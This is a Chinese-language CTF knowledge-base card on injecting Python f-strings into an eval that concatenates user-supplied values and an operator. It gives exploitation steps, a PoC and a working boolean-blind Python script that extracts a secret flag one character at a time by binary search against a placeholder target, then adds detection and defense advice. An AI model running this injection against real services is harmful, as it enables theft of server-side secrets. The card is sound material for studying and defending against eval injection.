---
id: ctf-web-python-eval-fstring-prefix-concat-injection
title: Python 3.6 f-string 注入：eval 拼接里把 op 设为 +f、第三段写成 ru{表达式}，repr 的单引号串被 f 前缀变成 f-string 求值（op 也被引号黑名单过滤时绕过）
type: scenario
domain: ctf
path: ctf/web
technique: python-eval-fstring-prefix-concat-injection
tags:
- python
- eval
- f-string
- expression-injection
- boolean-blind
- ctf
- web
- bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1452
  verified_at: '2026-12-21T03:27:08+08:00'
  notes: 已对照原文与截图核对：op 经同一黑名单过滤后改用 op=+f 把 repr 单引号串变 f-string、ru{FLAG<source or 14:x} 的 Tru1/True 映射 oracle 与原文 eval 演示一致；卡内无题名/比赛名/flag 值与原题 IP（已用占位符）；与同文引号破串卡为不同绕过原语，前提（op 是否被过滤）与版本要求（Python 3.6+）不同，并列保留。
url: /docs/ctf/web/ctf-web-python-eval-fstring-prefix-concat-injection/
draft: false
kb_aliases:
- f-string 注入
- eval 拼接 f-string
- +f 操作符注入
- f-string 布尔盲注
- Python 3.6 f-string 表达式求值
- PEP 498 注入
---

## 一句话结论

当 eval 拼接注入里 value 的引号被黑名单封死、连 op 也被同一 get_value 过滤（`op=+'` 破串失效）且运行在 Python 3.6+ 时，可把 op 设为 `+f`、第三段写成 `ru{表达式}`：拼接结果 `'T'+f'ru{表达式}'` 中 repr 给第三段加的单引号被 `f` 前缀「劫持」成 f-string 字面量，`{表达式}` 运行时求值；再用 f-string 格式说明符把比较真假映射成 `Tru1`/`True`（服务端据此输出 Invalid/True）做布尔盲注，二分法逐字符读 FLAG。

## 原理

- **f-string（PEP 498）**：Python 3.6 引入，`f'...{expr}...'` 在运行时计算 `expr` 并格式化。拼接 `str(repr('T')) + '+f' + str(repr('ru{表达式}'))` 得 `'T'+f'ru{表达式}'`——`+` 与 `f` 是 op 的 2 个字符（首字符 `+` 在白名单，第二字符不受限），`f` 紧贴 repr 的起始引号，使后面的字符串字面量成为 f-string。
- **第一段 'T' + 'ru…' 拼 True**：f-string 里 `{FLAG<source or 14:x}`：`FLAG<source` 为真 → True → 格式说明符 `x` 把 True 当整数格式化成 `1` → 'ru1' → 整串 'Tru1'（不是数字也不是 'True'/'False' → 服务端输出 **Invalid**）；为假 → `or 14` → `14:x` 得 `e` → 'rue' → 'True' → 服务端输出 **True**。于是「Invalid ⇔ FLAG<source」，构成布尔 oracle。
- **嵌套格式说明符变体**：`'Tru'+f'{sys.exit.__name__:{FLAG<source:1}.1}'`——动态格式说明符 `{FLAG<source:1}.1`：为真时内部 `{…:1}` 得 `1` → `format('exit','1.1')` → `'e'` → 'True'（输出 True）；为假时内部得 `0` → 说明符 `'0.1'` → `ValueError: '=' alignment not allowed in string format specifier` → Invalid。`sys.exit.__name__` 即 'exit'（已 import 的 `escape.__name__` 同理）。
- **为什么能绕过**: 与上一阶段相同的拼接结构，但黑名单 `( ) [ ] ' "` 只针对 value 字符；`+f` 和 `ru{FLAG<source or 14:x}` 都不含黑名单字符（`{ }`、`<`、`:`、`x` 均不在其中），op 第二字符 `f` 不受校验。
- **盲注**：`source = flag_prefix + chr(mid)`，响应 Invalid ⇔ `FLAG < source` ⇔ 下一字符 `< chr(mid)`；在 0x20..0x80 二分最小 mid，`chr(mid-1)` 入 flag。

## 触发条件

- 存在 eval 拼接注入（同型 `eval(repr(v1)+op+repr(v2))`），引号被黑名单拦死使 `+'` 破串失效，op 也经过同一过滤器。
- 服务端 Python ≥ 3.6（支持 f-string）。
- value1/value2 允许出现 `{ } < :` 等字符（原文黑名单只有 `( ) [ ] ' "`）。
- 响应能以 True/Invalid 等差异观测真假。

## 利用步骤

1. 尝试 `op=+'` 破串，若 op 也过黑名单（响应 Invalid）转入 f-string 路线。
2. 设 op=`+f`，value1=`T`，value2=`ru{FLAG<source or 14:x}`，source 随请求变化。
3. 判定：响应 Invalid → `FLAG<source` 为真；响应 True → 假（第一版 oracle 方向）。
4. 二分 `source = flag_prefix + chr(mid)` 找最小使之为真的 mid，`flag += chr(mid-1)`，逐字符累积。
5. 备选 oracle：`'Tru'+f'{sys.exit.__name__:{FLAG<source:1}.1}'`——True 表示 `FLAG<source` 为真、Invalid 为假（方向相反，注意与上一条区分）。

## PoC

```python
>>> str(repr('T')) + '+f' + repr('ru{FLAG<source or 14:x}')
"'T'+f'ru{FLAG<source or 14:x}'"
>>> eval("'T'+f'ru{1 or 14:x}'")
'Tru1'          # 服务端判 Invalid
>>> eval("'T'+f'ru{0 or 14:x}'")
'True'          # 服务端打印 True
```

```python
# 盲注脚本（思路，原文地址用占位符）
import requests, re

TARGET = 'http://target/cgi-bin/server.py'

def calc(v1, v2, op, s):
    r = requests.get(TARGET, params=dict(value1=v1, value2=v2, op=op, source=s))
    res = re.findall(r"<pre>\n>>>>([\s\S]*)\n>>> </pre>", r.content)[0].split('\n')[1]
    return res == 'Invalid'        # 本版 oracle：Invalid ⇔ FLAG < source

def bin_search(lo, hi, check, seq=range(0x20, 0x80)):
    while lo < hi:
        mid = (lo + hi) // 2
        if check(seq[mid]): hi = mid
        else: lo = mid + 1
    return seq[lo]

flag = ''
v1, v2, op = 'T', 'ru{FLAG<source or 14:x}', '+f'
while True:
    flag += chr(bin_search(0, len(range(0x20, 0x80)),
                           lambda mid: calc(v1, v2, op, flag + chr(mid))) - 1)
    print(flag)
```

## 变体与关联

- **关联（前一阶段）**：[[ctf-web-python-eval-repr-concat-op-quote-breakout-blind]]——op 第二字符可填单引号时的 `+'` 破串路线；本卡是 op 也被过滤后的 f-string 绕过路线，同一盲注框架。
- **关联（f-string 相关）**：[[binary-pwn-sandbox-escape-python-ast-joinedstr-ctypes-open]]（AST 白名单不递归 JoinedStr，f-string 绕过节点检查）、[[ctf-web-python-str-format-field-attribute-chain-flask-g-flag]]（str.format 字段属性链）。
- **变体**：op 需要以表达式合法的方式把 `f` 前缀接到字符串字面量前，原文用 `+f`（`'T'` 与 f-string 做字符串拼接）；`-f'…'`、`*f'…'` 之类会对字符串做数值运算报错而不成立。f-string 里可用任意可回显表达式（比较、长度、位运算）；除 `or 14:x` 外，还可用嵌套格式说明符 `{sys.exit.__name__:{FLAG<source:1}.1}` 做 oracle（见原理）。f-string 要求 Python 3.6+，目标版本低则失效。
- **边界**：value 不能含 `( ) [ ] ' "` 且 ≤64 字符；op 长 2 且首字符受限；服务端输出若不是 True/False/数字（如先 str()）则 oracle 不成立。

## 检测与防御

- **检测**：请求参数出现 `+f`、`{`、`}`、`:`（f-string 格式说明符）、`FLAG`、`source` 等组合；单个字符被高频枚举的二分盲注流量；响应在 True/Invalid 间交替。
- **防御**：不要 eval 拼接；用 `ast.literal_eval` 或自建解析器；op 全量白名单（不允许第二字符任意）；把敏感变量移出 eval 作用域；`eval(expr, {'__builtins__': {}})` 限制命名空间。
